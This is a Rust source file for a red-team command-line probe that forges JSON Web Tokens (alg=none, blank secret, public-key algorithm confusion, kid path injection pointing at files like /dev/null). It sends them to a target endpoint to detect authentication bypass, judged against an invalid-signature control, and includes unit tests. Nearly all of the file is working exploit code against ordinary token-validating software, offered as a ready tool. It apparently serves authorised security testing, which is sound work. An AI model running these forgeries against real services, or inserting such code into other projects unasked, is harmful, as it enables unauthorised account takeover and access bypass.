//! `krafter red-team jwt` — JWT attack probe. Parses a JWT, generates forged tokens
//! (alg=none, key confusion, blank secret, kid injection), and verifies
//! acceptance against a target endpoint.

use crate::cmd::ledger::row::{COULD_NOT_REPRODUCE, INCONCLUSIVE, PROVEN, Verdict};
use crate::config::Ctx;
use crate::{cmd, http};
use base64::Engine;
use base64::engine::general_purpose::URL_SAFE_NO_PAD;
use hmac::{Hmac, Mac};
use sha2::{Sha256, Sha384, Sha512};

const AUTH_HEADER_PREFIX: &str = "Bearer ";
const DEFAULT_HEADER_NAME: &str = "Authorization";
const DEFAULT_VERIFY_URL: &str = "/";

pub async fn run(args: Args, ctx: &Ctx) -> anyhow::Result<()> {
    let jwt = parse(&args.token)?;
    let attacks = all_attacks(
        &jwt,
        &args.algorithm,
        args.public_key.as_deref(),
        args.kid_path.as_deref(),
    );
    let client = ctx.client_for(None)?;
    let verify_url = args.verify_url.as_deref().unwrap_or(DEFAULT_VERIFY_URL);
    let header_name = args.header_name.as_deref().unwrap_or(DEFAULT_HEADER_NAME);
    let spec = cmd::base_spec(ctx, "GET", verify_url, &[], None)?;
    // Control: an invalid-signature token. If the endpoint accepts it too, it
    // is not validating signatures and no forgery below proves a bypass.
    let control = control_token(&jwt);
    let control_status = try_token(&client, &spec, header_name, &control)
        .await
        .status;
    eprintln!("krafter: jwt: control (invalid sig) -> {control_status}");
    let mut findings = Vec::new();
    for atk in &attacks {
        eprintln!("krafter: jwt: testing {}", atk.name);
        let outcome = try_token(&client, &spec, header_name, &atk.token).await;
        findings.push(classify(atk, outcome.status, control_status));
    }
    emit(&findings, control_status);
    Ok(())
}

async fn try_token(
    client: &reqwest::Client,
    base: &http::RequestSpec,
    header_name: &str,
    token: &str,
) -> http::Outcome {
    let value = if header_name.eq_ignore_ascii_case("Authorization") {
        format!("{AUTH_HEADER_PREFIX}{token}")
    } else {
        token.to_string()
    };
    let mut spec = base.clone();
    spec.headers = vec![http::RequestHeader::Text(header_name.to_string(), value)];
    http::send_once(client, &spec, http::NO_SNIPPET_LEN).await
}

const DEFAULT_ALGORITHM: &str = "HS256";

#[derive(clap::Args)]
pub struct Args {
    #[arg(long)]
    pub token: String,
    #[arg(long, default_value = DEFAULT_VERIFY_URL)]
    pub verify_url: Option<String>,
    #[arg(long)]
    pub header_name: Option<String>,
    #[arg(long)]
    pub public_key: Option<String>,
    #[arg(long)]
    pub kid_path: Option<String>,
    #[arg(long, default_value = DEFAULT_ALGORITHM)]
    pub algorithm: String,
}

struct AttackToken {
    pub name: &'static str,
    pub token: String,
    pub header: String,
}

const ALG_NONE: &str = "alg-none";
const ALG_CONFUSION: &str = "alg-confusion";
const BLANK_SECRET: &str = "blank-secret";
const KID_INJECT: &str = "kid-injection";
const HS256: &str = "HS256";
const BAD_SIG: &str = "ZGVhZGJlZWY";

fn all_attacks(
    jwt: &Jwt,
    algorithm: &str,
    pubkey: Option<&str>,
    kid_path: Option<&str>,
) -> Vec<AttackToken> {
    let mut attacks = vec![none_attack(jwt), blank_secret_attack(jwt, algorithm)];
    if let Some(key) = pubkey {
        attacks.push(confusion_attack(jwt, algorithm, key));
    }
    if let Some(kid) = kid_path {
        attacks.push(kid_injection_attack(jwt, kid));
    }
    attacks
}

fn none_attack(jwt: &Jwt) -> AttackToken {
    let f = forge(jwt, &[("alg", "none")]);
    AttackToken {
        name: ALG_NONE,
        token: format!("{}.{}.", f.header_b64, f.payload_b64),
        header: f.header_str,
    }
}

fn blank_secret_attack(jwt: &Jwt, algorithm: &str) -> AttackToken {
    let f = forge(jwt, &[("alg", algorithm)]);
    let sig = hmac_sign(b"", algorithm, &f.signing_input);
    AttackToken {
        name: BLANK_SECRET,
        token: format!("{}.{sig}", f.signing_input),
        header: f.header_str,
    }
}

fn confusion_attack(jwt: &Jwt, algorithm: &str, pubkey: &str) -> AttackToken {
    let f = forge(jwt, &[("alg", algorithm)]);
    let sig = hmac_sign(pubkey.as_bytes(), algorithm, &f.signing_input);
    AttackToken {
        name: ALG_CONFUSION,
        token: format!("{}.{sig}", f.signing_input),
        header: f.header_str,
    }
}

fn kid_injection_attack(jwt: &Jwt, path: &str) -> AttackToken {
    // /dev/null-style kid: force a symmetric alg so the empty keyfile is the HMAC key.
    let f = forge(jwt, &[("kid", path), ("alg", HS256)]);
    let sig = hmac_sign(b"", HS256, &f.signing_input);
    AttackToken {
        name: KID_INJECT,
        token: format!("{}.{sig}", f.signing_input),
        header: f.header_str,
    }
}

/// Valid structure, deliberately invalid signature. A server that checks
/// signatures must reject this; it is the control for the acceptance oracle.
fn control_token(jwt: &Jwt) -> String {
    let f = forge(jwt, &[]);
    format!("{}.{BAD_SIG}", f.signing_input)
}

// HMAC signing for JWT forgery. Dispatches on the HSxxx algorithm so a forged
// header's `alg` stays consistent with the signature it carries.

const HS384: &str = "HS384";
const HS512: &str = "HS512";

fn hmac_sign(key: &[u8], algorithm: &str, signing_input: &str) -> String {
    let msg = signing_input.as_bytes();
    let sig = match algorithm {
        HS384 => {
            let mut m = Hmac::<Sha384>::new_from_slice(key).unwrap();
            m.update(msg);
            m.finalize().into_bytes().to_vec()
        }
        HS512 => {
            let mut m = Hmac::<Sha512>::new_from_slice(key).unwrap();
            m.update(msg);
            m.finalize().into_bytes().to_vec()
        }
        _ => {
            let mut m = Hmac::<Sha256>::new_from_slice(key).unwrap();
            m.update(msg);
            m.finalize().into_bytes().to_vec()
        }
    };
    encode_part(&sig)
}

struct Forged {
    pub header_b64: String,
    pub payload_b64: String,
    pub header_str: String,
    pub signing_input: String,
}

fn forge(jwt: &Jwt, set: &[(&str, &str)]) -> Forged {
    let mut header = jwt.header_json.clone();
    if let Some(obj) = header.as_object_mut() {
        for &(k, v) in set {
            obj.insert(k.to_string(), serde_json::Value::from(v));
        }
    }
    let header_str = serde_json::to_string(&header).unwrap();
    let header_b64 = encode_part(header_str.as_bytes());
    let payload_b64 = encode_part(&jwt.payload);
    let signing_input = format!("{header_b64}.{payload_b64}");
    Forged {
        header_b64,
        payload_b64,
        header_str,
        signing_input,
    }
}

struct Jwt {
    pub payload: Vec<u8>,
    pub header_json: serde_json::Value,
}

fn parse(raw: &str) -> anyhow::Result<Jwt> {
    let parts: Vec<&str> = raw.splitn(3, '.').collect();
    if parts.len() < 2 {
        anyhow::bail!("not a JWT (expected header.payload[.signature])");
    }
    let header = decode_part(parts[0])?;
    let payload = decode_part(parts[1])?;
    let header_json: serde_json::Value = serde_json::from_slice(&header)
        .map_err(|e| anyhow::anyhow!("malformed header json: {e}"))?;
    Ok(Jwt {
        payload,
        header_json,
    })
}

fn decode_part(b64: &str) -> anyhow::Result<Vec<u8>> {
    URL_SAFE_NO_PAD
        .decode(b64)
        .map_err(|e| anyhow::anyhow!("base64 decode: {e}"))
}

fn encode_part(bytes: &[u8]) -> String {
    URL_SAFE_NO_PAD.encode(bytes)
}

struct Finding {
    pub attack: String,
    pub token: String,
    pub header: String,
    pub target_status: u16,
    pub verdict: &'static str,
}

fn emit(findings: &[Finding], control_status: u16) {
    // A forgery only proves a bypass when the endpoint rejects the bad-signature control.
    let exploited = findings.iter().any(|f| f.verdict == "VULNERABLE");
    let verdict = if exploited {
        Verdict::new(PROVEN, "JWT EXPLOITABLE")
    } else if control_status < REJECT_THRESHOLD {
        Verdict::new(
            INCONCLUSIVE,
            "INCONCLUSIVE: the bad-signature control was not rejected, so forgeries cannot be judged",
        )
    } else {
        Verdict::new(COULD_NOT_REPRODUCE, "JWT SAFE")
    };
    let results: Vec<serde_json::Value> = findings
        .iter()
        .map(|f| {
            serde_json::json!({
                "attack": f.attack,
                "header": f.header,
                "token": &f.token[..f.token.len().min(120)],
                "target_status": f.target_status,
                "verdict": f.verdict,
            })
        })
        .collect();
    super::emit(&serde_json::json!({
        "probe": "jwt",
        "status": verdict.status,
        "verdict": verdict.text,
        "control_status": control_status,
        "signature_validated": control_status >= REJECT_THRESHOLD,
        "attacks_probed": findings.len(),
        "vulnerable_count": findings.iter().filter(|f| f.verdict == "VULNERABLE").count(),
        "results": results,
    }));
}

const REJECT_THRESHOLD: u16 = 400;

/// A forgery is exploitable only if the endpoint rejects the invalid-signature
/// control (>=400) yet accepts this token (<400) — proof of a real bypass.
fn classify(attack: &AttackToken, status: u16, control_status: u16) -> Finding {
    let is_vuln = status < REJECT_THRESHOLD && control_status >= REJECT_THRESHOLD;
    Finding {
        attack: attack.name.to_string(),
        token: attack.token.clone(),
        header: attack.header.clone(),
        target_status: status,
        verdict: if is_vuln { "VULNERABLE" } else { "BLOCKED" },
    }
}

#[cfg(test)]
mod tests {

    const VALID_JWT: &str =
        "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.Zm9vYmFy";

    #[test]
    fn parse_valid_jwt() {
        let jwt = super::parse(VALID_JWT).unwrap();
        assert_eq!(jwt.header_json["alg"], "RS256");
        assert_eq!(jwt.header_json["typ"], "JWT");
    }

    #[test]
    fn none_attack_removes_signature() {
        let jwt = super::parse(VALID_JWT).unwrap();
        let attacks = super::all_attacks(&jwt, "HS256", None, None);
        let none = attacks.iter().find(|a| a.name == "alg-none").unwrap();
        assert!(none.token.ends_with('.'));
    }

    #[test]
    fn blank_secret_generates_signature() {
        let jwt = super::parse(VALID_JWT).unwrap();
        let attacks = super::all_attacks(&jwt, "HS256", None, None);
        let blank = attacks.iter().find(|a| a.name == "blank-secret").unwrap();
        let parts: Vec<&str> = blank.token.splitn(3, '.').collect();
        assert_eq!(parts.len(), 3);
        assert!(!parts[2].is_empty());
    }

    #[test]
    fn confusion_attack_uses_public_key() {
        let jwt = super::parse(VALID_JWT).unwrap();
        let attacks = super::all_attacks(&jwt, "HS256", Some("pubkey"), None);
        let confusion = attacks.iter().find(|a| a.name == "alg-confusion").unwrap();
        assert!(confusion.token.contains('.'));
    }

    #[test]
    fn kid_injection_forces_symmetric_alg() {
        let jwt = super::parse(VALID_JWT).unwrap();
        let attacks = super::all_attacks(&jwt, "HS256", None, Some("/dev/null"));
        let kid = attacks.iter().find(|a| a.name == "kid-injection").unwrap();
        assert!(
            kid.header.contains(r#""alg":"HS256""#),
            "kid attack must claim HS256"
        );
        assert!(kid.header.contains("/dev/null"));
    }

    #[test]
    fn exploit_requires_control_rejection() {
        let jwt = super::parse(VALID_JWT).unwrap();
        let atk = &super::all_attacks(&jwt, "HS256", None, None)[0];
        // Endpoint rejects invalid sig (401) but accepts the forgery (200): real bypass.
        assert_eq!(super::classify(atk, 200, 401).verdict, "VULNERABLE");
        // Endpoint accepts the invalid-sig control too: it ignores signatures, not provable.
        assert_eq!(super::classify(atk, 200, 200).verdict, "BLOCKED");
    }
}
